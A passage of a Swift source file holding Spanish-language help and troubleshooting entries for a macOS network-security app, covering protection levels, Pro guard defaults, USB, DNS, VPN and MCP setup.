                1. Desactiva el Wi-Fi de inmediato o desconecta el cable de red.
                2. Gestiona la amenaza (cierra procesos, ejecuta análisis).
                3. Después, comprueba el estado del asistente (faq_helper_troubleshooting).
                """
            ),
        ]
    }

    // MARK: - Settings

    private static func settingsEs() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "set_trusted_networks",
                title: "Redes registradas y niveles de protección por red",
                summary: "Registra la red actual como Casa, Trabajo, Compartir internet, etc., y define el nivel de protección de cada red (De confianza / Protección estándar / Bloqueo máximo).",
                details: """
                • Registrar: Registrar red actual → Registrar como «Casa» (De confianza) / Registrar como «Trabajo» (nivel de protección de la red: protección estándar) / Registrar como «Compartir conexión» (nivel de protección de la red: protección estándar) / Registrar con nombre personalizado…. Las redes se identifican por la dirección MAC de la puerta de enlace.
                • Cambiar de nivel: elige la red bajo «Red actual: …» o «Redes registradas (n)» y elige 🟢 / 🟡 / 🔴.
                • Renombrar o eliminar: Renombrar…, Cancelar registro, o Eliminar.
                """,
                recommendation: "Casa como 🟢 De confianza y Trabajo o Compartir internet como 🟡 Protección estándar funcionan bien. Es más seguro dejar sin registrar un Wi-Fi de oficina compartida, bajo Bloqueo máximo."
            ),
            LocalizedEntry(
                id: "set_away_default_level",
                title: "Protección predeterminada fuera de casa (nivel para redes no registradas)",
                summary: "Elige el nivel de protección que se aplica automáticamente al unirte a una red que no has registrado. Inicialmente 🔴 Bloqueo máximo.",
                details: """
                • Ajuste: «Protección predeterminada fuera: …» en el menú, luego 🟢 De confianza / 🟡 Protección estándar / 🔴 Bloqueo máximo.
                • También afecta a las funciones condicionadas a estar en una red no confiable, como la Protección contra amenazas DNS (solo fuera de casa), la conexión automática de VPN, la fijación ARP/NDP de la puerta de enlace, y la desactivación automática de Bluetooth.
                """,
                recommendation: "Si no usas servicios compartidos ni AirDrop fuera de casa, se recomienda encarecidamente dejarlo en Bloqueo máximo."
            ),
            LocalizedEntry(
                id: "set_manual_override",
                title: "Anulación manual y protección contra el olvido de revertir",
                summary: "Establece temporalmente un nivel de protección a mano durante una duración elegida. Vuelve a la detección automática cuando pasa el tiempo o cambia la red, para que no olvides restaurar la protección.",
                details: """
                • Ajuste: Anulación manual → un nivel (🟢 / 🟡 / 🔴) → una duración.
                • Duraciones: Hasta la desconexión (Recomendado), Durante 1 hora, Durante 4 horas, Hasta que se desactive manualmente.
                • Borrar: Anulación manual → Volver a la detección automática, o «🔄 Borrar anulación manual (Auto)» en la parte superior del menú.
                • Liberar una contención Air-Gap también borra cualquier anulación manual.
                """,
                recommendation: "Al relajar temporalmente la protección para una presentación o trabajo de desarrollo, usa Hasta la desconexión o Durante 1 hora para no quedar nunca sin protección fuera de casa."
            ),
            LocalizedEntry(
                id: "set_pro_default_guards",
                title: "Protecciones activadas automáticamente con Pro, y protecciones opcionales",
                summary: "Al activar por primera vez una licencia Pro, se activan automáticamente las protecciones de defensa autónoma que se limitan sobre todo a notificar, dan pocas falsas alarmas y no necesitan permisos ni configuración adicionales. Lo que pueda estorbar el uso normal, o que requiera permisos, configuración o comunicación externa adicionales, sigue siendo opcional. Después, se respeta la elección de activación/desactivación que hagas para cada protección.",
                details: """
                • Activadas automáticamente (una vez, al activar Pro por primera vez): bloqueo automático de puertos de escucha desconocidos, detección de escaneo de puertos entrante (incluido el bloqueo automático de 10 minutos del origen del escaneo), detección de fuerza bruta SSH (solo actúa con el inicio de sesión remoto activado), detección de ransomware mediante archivos señuelo y por entropía, honeytokens de credenciales, bloqueo automático al detectar suplantación ARP, desconexión de red automática al detectar malware con XProtect, auditoría periódica de registros, supervisión de manipulación de archivos críticos del sistema, supervisión de manipulación de lockfiles de dependencias, detección de shell inversa y supervisión de cambios en los ajustes de red. Al activar los cortes de ARP y XProtect, aparece un aviso único que lo explica.
                • Activadas por defecto con Pro: Protección web y correo, vigilancia de registros de inicio automático (LaunchAgent/Daemon), Protección contra amenazas DNS (solo en redes fuera de casa) y Protección de enlaces (bloqueo automático de sitios claramente fraudulentos).
                • Desactivadas por defecto (opcionales): bloqueo automático ClickFix, detección de riesgos de Docker, protección física del puerto BadUSB, bloqueo automático de almacenamiento USB, fijación ARP/NDP de la puerta de enlace, desactivación automática de Bluetooth, registro de ejecución de procesos, supervisión de acceso a credenciales del navegador, túnel VPN, emparejamiento del Sensor, verificación activa de vulnerabilidades y verificación de firmas de npm. Cada una puede interrumpir el uso normal (corte de red, dispositivos de entrada, unidades externas, audio), necesita un permiso o una instalación adicional (Acceso total al disco, Accesibilidad, blueutil), requiere ajustes propios como una lista de permitidos, o se comunica con un servidor externo. El proveedor de la Protección contra amenazas DNS es tu elección.
                • Activada por defecto incluso en la edición gratuita: protección del portapapeles (claves API y comandos ClickFix).
                • Las protecciones añadidas en versiones posteriores reciben su propio valor predeterminado, una sola vez, para los usuarios Pro existentes. Una protección que desactives sigue desactivada aunque la licencia se vuelva a activar. Si se retira la licencia, las protecciones exclusivas de Pro se desactivan, y las que estaban activadas vuelven a activarse por defecto en la siguiente activación de Pro.
                • Marcas del menú: ✅ significa que el ajuste está activado y la protección funciona. 🟡 significa que funciona solo en parte (asistente sin conexión, extensión del sistema pendiente de aprobación, archivos ilegibles). ⚠️ significa que el ajuste está activado pero la protección no funciona (Pro inactivo, asistente sin conexión, entrada ilegible, nada que vigilar, ningún señuelo colocado). El motivo aparece entre corchetes al final del elemento y en su ayuda emergente. El mismo estado es liveState y liveStateReason en `get_guard_status`.
                • Cuando la licencia no se puede verificar al iniciar: si la licencia guardada no es válida (Pro caducado, emitida para otro Mac, firma no válida), poco después del inicio una notificación nombra las protecciones que siguen activadas pero detenidas. Justo después de activar Pro por primera vez, otra notificación indica qué se activó, qué activa usted y qué aún no funciona (aprobación del asistente, de la extensión del sistema, acceso total al disco, registro de carpetas a vigilar).
                • Autosupervisión (reinicio tras un cierre inesperado): desactivada por defecto. Si acepta en el elemento de menú «Autosupervisión…», el pequeño programa de vigilancia incluido en la app se registra como elemento de inicio (puede que deba aprobarlo en Ajustes del Sistema). Su estado aparece en el menú y en `get_detection_coverage` (liveState y liveStateReason de T1685). Se desactiva desde el mismo elemento y la desinstalación también la elimina. Al activarlo, el vigilante empieza a funcionar enseguida. Si se requiere aprobación en Ajustes del Sistema, funciona después de aprobarlo.
                • Cuando las notificaciones de macOS no están permitidas, o el estilo es «Ninguno», las alertas no aparecen en pantalla (siguen en el historial de notificaciones). Aparece una línea «Las notificaciones no están permitidas…» en la parte superior del menú y un aviso en las ventanas de diagnóstico e historial de notificaciones. La guía de primer uso tiene también una página sobre notificaciones y los permisos que se necesitarán después (acceso total al disco, extensión del sistema, accesibilidad, localización).
                """,
                recommendation: "Después de activar Pro, comprueba las marcas ✅ en el menú. Deja desactivadas las protecciones que no encajen con tu uso (por ejemplo Docker si no lo usas), y activa lo que necesites (por ejemplo la VPN si usas a menudo Wi-Fi público)."
            ),
            LocalizedEntry(
                id: "set_usb_whitelist",
                title: "Ajustes de protección USB / BadUSB (lista de permitidos de teclados y permisos de almacenamiento) (Pro)",
                summary: "Gestiona teclados de confianza y dispositivos de almacenamiento USB de trabajo en listas de permitidos, y define el permiso de almacenamiento como Solo lectura o Lectura y escritura.",
                details: """
                • Abrir: «Monitor de puertos y dispositivos» → «Ajustes de protección USB / BadUSB…».
                • Teclados: se añaden al elegir «Confiar y permitir» en la ventana de aprobación; se pueden quitar aquí.
                • Almacenamiento: se añade al elegir «Permitir lectura y escritura» o «Permitir como solo lectura» en el diálogo de conexión; cambia el permiso o quítalo aquí. Si cambias un dispositivo que no está conectado, desconéctalo y vuelve a conectarlo para que el cambio se aplique.
                • El análisis de ClamAV al conectar también se ejecuta para los dispositivos permitidos. Se ejecuta en segundo plano y el dispositivo se puede usar mientras tanto.
                """,
                recommendation: "En los Mac que manejan datos sensibles, registrar el almacenamiento como Solo lectura reduce considerablemente el riesgo de fugas de datos."
            ),
            LocalizedEntry(
                id: "set_watched_folders",
                title: "Carpetas supervisadas por la Protección web y correo (Pro)",
                summary: "Añade, quita o restablece las carpetas supervisadas por la protección de descargas (vigilancia FSEvents y análisis automáticos).",
                details: """
                • Carpetas predeterminadas: `~/Downloads`, `~/Desktop`, `~/Documents`, y la carpeta de descargas de Mail.
                • Editar: «Protección web y correo (Análisis automático de descargas) (Pro)» → «📁 Carpetas supervisadas» → «⚙️ Gestionar carpetas supervisadas…».
                • Restablecer: «🔄 Restablecer predeterminados».
                • El historial de análisis reciente (hasta 5 mostrados) y «Borrar historial de análisis» están en el mismo menú.
                """,
                recommendation: "Si cambiaste dónde guardan los archivos tu navegador o tus apps de chat, asegúrate de añadir esa carpeta."
            ),
            LocalizedEntry(
                id: "set_dns_policy",
                title: "Proveedor y política de la Protección contra amenazas DNS (Pro)",
                summary: "Elige el proveedor DNS seguro que bloquea dominios maliciosos, y cuándo se aplica (solo fuera de casa / siempre).",
                details: """
                • Ajuste: «Protección contra amenazas DNS (Bloquear malware y C2) (Pro)» → «Proveedor DNS: …» y «⚙️ Política de aplicación».
                • Proveedores: Quad9 (Bloqueo automático de malware y C2) / Cloudflare Security (1.1.1.2) / AdGuard DNS (Bloquear amenazas y publicidad) / CleanBrowsing (Filtro de seguridad).
                • Política: «Solo en Wi-Fi no seguro (Recomendado)» o «Siempre activo en todas las redes (incluidas las de confianza)». Con la opción de solo fuera de casa, se restauran los ajustes DNS originales en redes de confianza.
                • El elemento de estado en el menú abre los ajustes de red para que puedas confirmar qué se está aplicando.
                """,
                recommendation: "Para la mayoría, Quad9 con la política de solo fuera de casa es una buena elección. Evita la política siempre activa si necesitas un DNS interno de empresa."
            ),
            LocalizedEntry(
                id: "set_link_guard_modes",
                title: "Modo, actualización automática, extensión del sistema y permiso temporal de la Protección de enlaces (Pro)",
                summary: "Configura el modo de la Protección de enlaces, la actualización automática de la lista de amenazas, el estado de aprobación de la extensión del sistema, y cómo permitir sitios bloqueados por error.",
                details: """
                • Modo: «Protección de enlaces (detección de conexiones de phishing) (Pro)» → «Desactivado», «Preguntar primero (bloquear si no hay respuesta)», o «Bloquear automáticamente los sitios de phishing evidentes (recomendado)». El modo Advertencia solo funciona cuando la extensión del sistema está activa.
                • Actualización automática: haz clic en «Actualización automática: activada (solo recepción)» para desactivarla. Sigue funcionando con los datos incluidos y la detección de homógrafos. La versión de la lista y el número de dominios se muestran en el menú.
                • Punto de aplicación: «Aplicación: extensión del sistema (compatible con DoH)», «Aplicación: alternativa mediante hosts», «Activando la extensión del sistema…», o un error de extensión del sistema. Mientras la aprobación está pendiente, aparece «Aprobar la extensión del sistema (abrir Ajustes del Sistema)…».
                • Permitir/bloquear: «Permitir una vez (5 min)» en una notificación de bloqueo y «Permitir» en el panel de advertencia permiten el sitio cada uno durante 5 minutos, y el permiso termina a tiempo aunque se cierre y se vuelva a abrir la app. «Bloquear» en el panel de advertencia se recuerda.
                """,
                recommendation: "Aprueba la extensión del sistema y usa el bloqueo automático con la actualización automática activada para la protección más eficaz."
            ),
            LocalizedEntry(
                id: "set_vpn_backend",
                title: "Ajustes de backend del túnel VPN (WireGuard / Tailscale) (Pro)",
                summary: "Elige el backend del túnel VPN, importa una configuración de WireGuard, selecciona un nodo de salida de Tailscale, y configura el interruptor de corte.",
                details: """
                • Abrir: «Monitor de puertos y dispositivos» → «Túnel VPN (anti-MITM en redes no confiables) (Pro)» → «Backend».
                • WireGuard: «Importar configuración WireGuard (.conf)…» → «Conexión automática en redes no confiables». También «Conectar ahora», «Desconectar» y «Eliminar configuración». El estado muestra por ejemplo «🟢 Conectado (último handshake hace N s)», y el interruptor de corte siempre está activo. Si falta `wireguard-tools`, aparecen instrucciones de instalación.
                • Tailscale: elige un nodo bajo «Exit-Node» («(ninguno — protección desactivada)» para desactivarlo). También «Actualizar candidatos» y «Actualizar estado». «Kill-switch: activado (HTTPS y DNS no se detienen)» es opcional y está desactivado por defecto. No se detienen HTTPS (puerto 443), DNS, DHCP, ping ni el UDP que usa Tailscale.
                • Ejemplos de líneas de estado: «⚪️ Sin conexión (elija «Conectar ahora»)», «🟡 El nodo de salida seleccionado está sin conexión».
                """,
                recommendation: "Si ya usas Tailscale, elige Tailscale; si no, la configuración WireGuard de tu proveedor VPN es la opción más sencilla."
            ),
            LocalizedEntry(
                id: "set_language",
                title: "Idioma de visualización (respuestas de la app y de MCP)",
                summary: "RoamSwitch puede mostrarse en 10 idiomas (日本語, English, 简体中文, 繁體中文, 한국어, Deutsch, Français, Español, Italiano, Português). Las respuestas del servidor MCP y esta base de conocimiento usan el mismo idioma.",
                details: """
                • Ajuste: elige en el menú bajo «Idioma / Language». «Seguir ajustes del sistema» usa el idioma preferido de macOS.
                • MCP: el servidor MCP lee el idioma elegido en la app. Si sigue al sistema y el idioma del sistema no está admitido, responde en inglés.
                • La herramienta `get_app_help` acepta un argumento `language` para elegir el idioma de respuesta en cada llamada. Las búsquedas encuentran coincidencias de palabras clave en cualquier idioma.
                """,
                recommendation: "Para hablar con tu asistente de IA en un idioma distinto al de la app, usa el argumento `language` de `get_app_help`."
            ),
        ]
    }

    // MARK: - Troubleshooting: setup

    private static func troubleshootingEsSetup() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "faq_free_vs_pro",
                title: "Diferencia entre la edición gratuita y la versión Pro de por vida",
                summary: "La edición gratuita incluye, sin límite de tiempo, el cambio automático de protección según la red, la auditoría de seguridad, y un conjunto de herramientas de comprobación manual. Pro desbloquea la contención automática, las defensas en tiempo real y los avisos de patrulla.",
                details: """
                [Gratis]
                • Cambio automático del filtro de paquetes PF de 3 niveles por red, con conexiones entrantes de compartición rechazadas y AirDrop detenido, y ambos restaurados automáticamente
                • Auditoría de seguridad del Mac, estado de XProtect, y comprobación de seguridad de archivo/app
                • Listas de puertos expuestos y dispositivos USB
                • Auditoría de seguridad de enlaces, auditoría manual de fugas de secretos/claves API, protección del portapapeles
                • Comprobación de CVE de paquetes, verificación activa de vulnerabilidades, Auditoría de registros de seguridad Mac, historial de notificaciones
                • Análisis manuales de ClamAV y gestión de cuarentena
                • Integración del servidor MCP
                [Pro de por vida (compra única 2980 ¥ / 19,99 $, hasta 2 Mac)]
                • Detección de ransomware mediante archivos señuelo con Air-Gap, corte automático vinculado a XProtect, defensa ClickFix
                • Bloqueo automático de puertos de escucha desconocidos, aislamiento de servidores de desarrollo
                • Bloqueo automático de suplantación ARP, fijación ARP/NDP de la puerta de enlace, túnel VPN (WireGuard / Tailscale), avisos de gemelo malvado
                • Protección de teclado BadUSB, bloqueo automático de almacenamiento USB
                • Protección web y correo (análisis automático, cuarentena, avisos de Pickle), Protección contra amenazas DNS, Protección de enlaces
                • Vigilancia de registros de inicio automático, detección de riesgos de Docker, supervisión de manipulación de archivos críticos, auditoría periódica de registros
                • Desactivación automática de Bluetooth, notificaciones de amenazas en tiempo real, avisos de patrulla, actualizaciones de definiciones y análisis programados, exportación CSV de registros
                """,
                recommendation: "Elige Pro si necesitas contención automática, defensa en tiempo real y supervisión en segundo plano."
            ),
            LocalizedEntry(
                id: "faq_homebrew_clamav",
                title: "Configurar ClamAV (análisis antivirus) y Homebrew",
                summary: "El análisis antivirus usa ClamAV, un software de código abierto instalable con Homebrew. Sin él, la integración con XProtect y todas las funciones propias de RoamSwitch siguen funcionando.",
                details: """
                • Homebrew: el gestor de paquetes para macOS (https://brew.sh/).
                • Pasos:
                  1. Ejecuta en Terminal el comando oficial de instalación de Homebrew (indicado en https://brew.sh/).
                  2. Ejecuta `brew install clamav`. «📥 Instalar ClamAV mediante Homebrew…» en el menú también abre instrucciones.
                  3. Elige «🛡️ ClamAV (Antivirus gratuito)» → «🔄 Actualizar base de virus ahora».
                • Activados por ClamAV: análisis rápido (Descargas/Escritorio), análisis de carpeta, análisis en la Protección web y correo y para almacenamiento USB, y el análisis programado de la patrulla.
                • Sin ClamAV: el filtrado de paquetes, la supervisión de puertos, el análisis de enlaces, la comprobación de firma estática y más siguen funcionando.
                """,
                recommendation: "Instala Homebrew y ClamAV si quieres que las descargas y el almacenamiento USB se analicen automáticamente."
            ),
            LocalizedEntry(
                id: "faq_blueutil_setup",
                title: "Desactivación automática de Bluetooth (Pro) y configuración de blueutil",
                summary: "Desactivar automáticamente el Bluetooth fuera de casa requiere la herramienta de código abierto `blueutil`.",
                details: """
                • Contexto: macOS no ofrece una API pública para que las apps alternen la alimentación del Bluetooth, así que se usa la herramienta de línea de comandos `blueutil`.
                • Pasos:
                  1. Ejecuta `brew install blueutil` en Terminal (o usa «📥 Instalar blueutil mediante Homebrew…» en el menú).
                  2. Activa «Monitor de puertos y dispositivos» → «Desactivación automática de Bluetooth en redes no confiables (Pro)».
                • Si no está instalado: nada más se ve afectado, y el menú muestra «🔵 Desactivación automática de Bluetooth (no instalado)».
                """,
                recommendation: "Para evitar el rastreo por radio y las vulnerabilidades de Bluetooth en Wi-Fi público, ejecuta `brew install blueutil` y actívalo."
            ),
            LocalizedEntry(
                id: "faq_helper_troubleshooting",
                title: "Qué hacer cuando aparece «⚠️ Asistente no conectado»",
                summary: "Pasos de recuperación cuando RoamSwitch no puede comunicarse con la herramienta asistente con privilegios (RoamSwitchHelper).",
                details: """
                1. Elige «⚠️ Aprobar el asistente…» en el menú y sigue los pasos que se muestran.
                2. Abre Ajustes del Sistema → General → Elementos de inicio y extensiones y asegúrate de que RoamSwitchHelper esté activado bajo Permitir en segundo plano.
                3. Asegúrate de que RoamSwitch está en la carpeta Aplicaciones (faq_install_location).
                4. Pulsa «Reintentar el registro del asistente» en la ventana de bienvenida.
                5. Si sigue fallando, ejecuta `sudo killall RoamSwitchHelper` en Terminal para reiniciar el asistente (launchd lo relanza automáticamente), y luego vuelve a abrir RoamSwitch.
                """,
                recommendation: "Si el asistente deja de responder justo después de una actualización de macOS, comprueba primero el interruptor de Elementos de inicio, y luego prueba `sudo killall RoamSwitchHelper`."
            ),
            LocalizedEntry(
                id: "faq_install_location",
                title: "Ubicación de la app (iniciada fuera de la carpeta Aplicaciones)",
                summary: "macOS no registra el asistente con privilegios para una app que esté fuera de la carpeta Aplicaciones, así que RoamSwitch debe colocarse en `/Applications` o `~/Applications` y ejecutarse desde ahí.",
                details: """
                • Ubicaciones que no permiten registro: Descargas o Escritorio, ejecución desde una imagen de disco (.dmg) todavía montada, o cuando Gatekeeper App Translocation ha movido la app a una ubicación temporal de solo lectura.
                • Orientación: la bienvenida comprueba la ubicación al iniciar y ofrece «Mover a Aplicaciones y reiniciar» u «Abrir Aplicaciones en el Finder».
                • Tras mover la app: pulsa «Comprobar de nuevo» o reinicia, y luego aprueba el asistente.
                """,
                recommendation: "Arrastra RoamSwitch desde la imagen de disco a la carpeta Aplicaciones y ejecútalo desde ahí."
            ),
            LocalizedEntry(
                id: "faq_system_extension_approval",
                title: "Aprobar la extensión del sistema de la Protección de enlaces",
                summary: "Para que la Protección de enlaces funcione al máximo (compatible con DoH, modo Advertencia), debe aprobarse la extensión del sistema de filtrado de contenido. Hasta entonces, usa la alternativa mediante /etc/hosts.",
                details: """
                • Pasos: «Protección de enlaces (detección de conexiones de phishing) (Pro)» → «Aprobar la extensión del sistema (abrir Ajustes del Sistema)…» → Ajustes del Sistema → General → Elementos de inicio y extensiones, y luego permite la extensión de red de RoamSwitch.
                • Tras la aprobación: el menú muestra «Aplicación: extensión del sistema (compatible con DoH)».
                • Si aparece un error de extensión del sistema: asegúrate de que la app está en la carpeta Aplicaciones, y luego vuelve a seleccionar un modo de Protección de enlaces para reintentarlo.
                • Este método no requiere revisión de la App Store ni solicitud de permiso adicional (firmada con Developer ID y notarizada).
                • Si olvidó aprobarla: tras 10 minutos de espera recibe una notificación y el elemento Protección de enlaces del menú muestra 🟡. Puede abrir la pantalla en cualquier momento desde «Aprobar la extensión del sistema (abrir Ajustes del Sistema)…» en el menú. Hasta que se apruebe solo actúa la lista de /etc/hosts.
                """,
                recommendation: "Aprueba la extensión del sistema para que la protección se mantenga incluso cuando tu navegador use DNS sobre HTTPS."
            ),
            LocalizedEntry(
                id: "faq_mcp_setup",
                title: "Configurar el servidor MCP (Claude Desktop, Claude Code y otros)",
                summary: "Cómo registrar el servidor MCP incluido en RoamSwitch con un cliente de IA compatible con MCP.",
                details: """
                • Ruta del binario: `/Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`
                • Claude Desktop: añade la ruta del binario como `command` bajo `mcpServers` en `~/Library/Application Support/Claude/claude_desktop_config.json`.
                • Claude Code: `claude mcp add roamswitch /Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`
                • Otros clientes (Codex CLI y más): https://roamswitch.com/mcp-setup.html
                • Idioma de respuesta: sigue el ajuste «Idioma / Language» de la app. `get_app_help` acepta un argumento `language` por llamada.
                • La comunicación con el servidor MCP es solo mediante stdio local. Las herramientas MCP que contactan con un host externo son `run_npm_audit_signatures` (registro de npm), solo Pro y opcional, y `audit_url_safety` una vez activadas sus comprobaciones de red (solicitudes HEAD a lo largo de las redirecciones de un enlace y consultas DNS para una dirección de correo; desactivadas de forma predeterminada). `run_active_vuln_scan` sondea 127.0.0.1, y `get_exposed_ports` envía un HTTP GET a 127.0.0.1 por cada puerto expuesto para leer sus cabeceras. Las herramientas de diagnóstico pueden enviar un ping ICMP a la puerta de enlace predeterminada de la red local para averiguar su dirección MAC.
                """,
                recommendation: "Una vez registrado, pídele a tu IA algo como «Comprueba el estado de seguridad de mi Mac con RoamSwitch» y te explicará los resultados de la auditoría."
            ),
        ]
    }

    // MARK: - Troubleshooting: operation

    private static func troubleshootingEsOperation() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "faq_network_cut_off",
                title: "Internet dejó de funcionar de repente (contención Air-Gap / nivel de protección)",
                summary: "El Air-Gap de emergencia o el Bloqueo máximo de RoamSwitch podrían estar deteniendo el tráfico. Cómo encontrar la causa y liberarlo.",
                details: """
                • Comprobar: busca una ventana de emergencia, y revisa el historial de notificaciones en busca de alertas como DEFENSA AUTOMÁTICA CRÍTICA, XProtect, suplantación ARP, o ejecución de comandos sospechosos. El Wi-Fi también podría haberse desactivado.
                • Liberar: usa el botón de liberar en la ventana de emergencia o la notificación. La red y el Wi-Fi vuelven.
                • Restauración automática: con disparadores de baja confianza (como ClickFix), la red de seguridad del asistente restaura la red en 10 minutos incluso sin liberarlo. Con los de alta confianza (archivo señuelo de ransomware, hallazgo de XProtect) la red no se reabre sola: tras hasta 1 hora pasa al modo degradado hasta que lo liberes desde la ventana de emergencia o la notificación. Lo mismo se aplica tras cerrar la app, un fallo o un reinicio.
                • Justo después de arrancar: el tráfico puede estar restringido por la puerta de arranque hasta 90 segundos.
                • Otras causas: el Bloqueo máximo bloquea el tráfico entrante pero no impide el uso saliente normal, como navegar por la web. Comprueba también el interruptor de corte de la VPN (mientras el túnel está caído), el resolutor de la Protección contra amenazas DNS, y los bloqueos de la Protección de enlaces.
                """,
                recommendation: "Cuando se active la contención, lee la notificación que la desencadenó y libérala una vez confirmes que es seguro. Si una protección se activa a menudo por error, puedes desactivarla individualmente desde el menú."
            ),
            LocalizedEntry(
                id: "faq_quarantine_false_positive",
                title: "Restaurar una descarga puesta en cuarentena por error",
                summary: "Cómo restaurar tu propio script o binario de desarrollo puesto en cuarentena como falso positivo, y excluirlo de los análisis.",
                details: """
                1. Abre Protección contra malware → «📦 Gestionar archivos en cuarentena…».
                2. Selecciona el archivo entre los archivos en cuarentena (se muestran la ruta original, el nombre de la amenaza y el momento de la cuarentena).
                3. Para un falso positivo seguro, pulsa «Excluir y restaurar»: vuelve a su ubicación original y esa ruta se excluye de futuros análisis. Para restaurar solo una vez, pulsa «Restaurar».
                4. Para deshacer una exclusión, pulsa «Quitar exclusión» en «Rutas excluidas de los análisis», en la misma ventana.
                5. Para dejar de supervisar una carpeta entera, ajusta «⚙️ Gestionar carpetas supervisadas…» bajo Protección web y correo.
                """,
                recommendation: "Si no puedes estar seguro de que un archivo es seguro, no lo restaures; elige Eliminar permanentemente."
            ),
            LocalizedEntry(
                id: "faq_eicar_test",
                title: "Coloqué un archivo de prueba EICAR pero no recibí ninguna notificación",
                summary: "Es intencionado. La firma de prueba EICAR es una prueba inofensiva, así que no aparece ningún aviso y nada se pone en cuarentena. La detección se registra en el historial de notificaciones.",
                details: """
                • Cómo confirmarlo: comprueba en «Auditoría de seguridad Mac» → «🔔 Historial de notificaciones…» si aparece «🧪 Firma de prueba EICAR detectada (inofensiva)».
                • El archivo: se queda donde está.
                • Para probar la ruta de alerta real: usa las simulaciones en la parte inferior de Protección contra malware («Simulación de defensa contra ransomware», «Simulación de Air-Gap por detección de malware», «Simulación de detección de riesgos de Docker»).
                """,
                recommendation: "Elimina el archivo EICAR cuando termines de probar."
            ),
            LocalizedEntry(
                id: "faq_dev_server_blocked",
                title: "No se puede acceder a mi servidor de desarrollo o app de recepción LAN desde otros dispositivos",
                summary: "El bloqueo automático de puertos de escucha desconocidos podría estar bloqueando un programa que acaba de empezar a exponer un puerto. Sigue siendo accesible desde el propio Mac.",
                details: """
                • Comprobar: busca en el historial de notificaciones «Puerto de escucha desconocido bloqueado automáticamente».
                • Permitir: usa el botón «Permitir» de la notificación, o «Puertos expuestos públicamente» → el puerto → la pantalla de auditoría de puertos. Permitirlo se aplica de forma permanente, por ejecutable.
                • Frente al aislamiento manual: un puerto que aislaste tú mismo con «Aislar puerto» se restaura con «Desaislar» en la pantalla de auditoría de puertos.
                • Nivel de protección: en una red con Bloqueo máximo, el cortafuegos bloquea por completo las conexiones entrantes. Para permitir el acceso desde la LAN, registra esa red y ajústala a Protección estándar o De confianza.
                """,
                recommendation: "Permite una vez las apps de recepción LAN que uses habitualmente, como LocalSend o Syncthing, y no volverán a bloquearse."
            ),
            LocalizedEntry(
                id: "faq_link_guard_false_block",
                title: "La Protección de enlaces bloquea un sitio legítimo / mantiene una conexión en espera",
                summary: "Qué hacer cuando la Protección de enlaces bloquea un sitio por error o lo mantiene en espera en modo Advertencia.",
                details: """
                • Permitir temporalmente: «Permitir una vez (5 min)» en la notificación de bloqueo, o «Permitir» en el panel de advertencia. Ambos duran 5 minutos.
                • Elección recordada: solo «Bloquear» en el panel de advertencia se recuerda. «Permitir» dura 5 minutos.
                • Una conexión en espera se bloqueó sola: el modo Advertencia bloquea si no hay respuesta en unos 8 segundos (falla cerrado). Ese resultado no se guarda en caché, así que recargar la página vuelve a preguntar.
                • No se ve la notificación: con el estilo de notificación de aviso, los botones pueden quedar ocultos, así que también aparece un panel en primer plano. Durante el modo No molestar, revisa el historial de notificaciones.
                • Desactivar temporalmente: cambia el modo a «Desactivado». «Preguntar primero (bloquear si no hay respuesta)» sigue reteniendo las conexiones coincidentes, así que no desactiva la función.
                """,
                recommendation: "Si una herramienta de trabajo se bloquea repetidamente, comprueba que el dominio no tenga erratas ni se parezca sospechosamente a otro antes de permitirlo."
            ),
            LocalizedEntry(
                id: "faq_keyboard_blocked",
                title: "Mi teclado externo no escribe (protección BadUSB)",
                summary: "La protección física del puerto contra BadUSB está bloqueando la entrada de un teclado que no está en la lista de permitidos hasta que lo apruebes.",
                details: """
                • Aprobar: haz clic en «Confiar y permitir» en la ventana «⚠️ Dispositivo USB / teclado desconocido detectado» (usa el teclado integrado o el trackpad).
                • No encuentras la ventana: desconecta y vuelve a conectar el dispositivo para que vuelva a aparecer.
                • Docks y conmutadores KVM: los dispositivos con función de teclado integrada también están cubiertos. Permítelos si son tuyos.
                • Permiso de Accesibilidad: el bloqueo alternativo usado cuando el dispositivo no puede tomarse de forma exclusiva depende del permiso de Accesibilidad.
                • Revocar: quítalo en «Ajustes de protección USB / BadUSB…».
                """,
                recommendation: "No permitas un dispositivo que haya activado el aviso de escritura guionizada; desconéctalo."
            ),
            LocalizedEntry(
                id: "faq_vpn_troubleshooting",
                title: "El túnel VPN no se conecta / no pasa tráfico",
                summary: "Qué comprobar cuando el backend de WireGuard o Tailscale no funciona.",
                details: """
                • WireGuard: confirma que `brew install wireguard-tools` está instalado y que se ha importado una `.conf`. Si el estado muestra «🟡 Sin respuesta (último handshake …)», comprueba el servidor VPN y las claves y el punto final de la configuración. El interruptor de corte está activado, así que no pasa nada hasta que se establece el túnel.
                • Tailscale: confirma que la CLI está instalada y con sesión iniciada (si no, el menú de la VPN muestra el motivo y qué hacer) y que hay un nodo de salida seleccionado. Si aparece «🟡 El nodo de salida seleccionado está sin conexión», elige otro.
                • Tailscale desde la App Store: el nodo de salida no puede establecerse desde fuera de la app, elígelo en la app de Tailscale.
                • Interruptor de corte de Tailscale: en algunas redes puede interferir con la conectividad propia de Tailscale; desactívalo si no puedes conectarte.
                • Que se desconecte automáticamente en redes de confianza es el comportamiento esperado.
                """,
                recommendation: "Empieza por la línea de estado en el menú: el handshake para WireGuard, el estado del nodo de salida para Tailscale."
            ),
            LocalizedEntry(
                id: "faq_log_audit_repeated_alerts",
                title: "Las notificaciones de la auditoría de registros no dejan de llegar",
                summary: "Las notificaciones de un mismo tipo siguen llegando porque siguen apareciendo líneas de ese tipo. Las anomalías estadísticas cuyo tipo no se puede determinar no se notifican.",
                details: """
                • Cuando un tipo continúa: la línea de frecuencia anterior muestra cómo se compara con lo habitual. La frecuencia anterior se aprende en 3 comprobaciones.
                • Lo que no se notifica: los patrones nuevos y los picos de frecuencia cuyo tipo no se puede determinar. Aparecen en el historial de notificaciones como «Auditoría de registros: patrones nuevos sin clasificar: N».
                • Causas habituales: contraseñas de sudo o de inicio de sesión mal escritas, intentos de contraseña por SSH desde fuera, cierres inesperados de apps tras una actualización.
                • Para detenerlo: desactive «Auditoría periódica de registros (Pro)» en el menú (la auditoría manual sigue disponible).
                """,
                recommendation: "Si los fallos de inicio de sesión SSH continúan y no necesita el inicio de sesión remoto, desactívelo en Ajustes del Sistema > General > Compartir."
            ),
            LocalizedEntry(
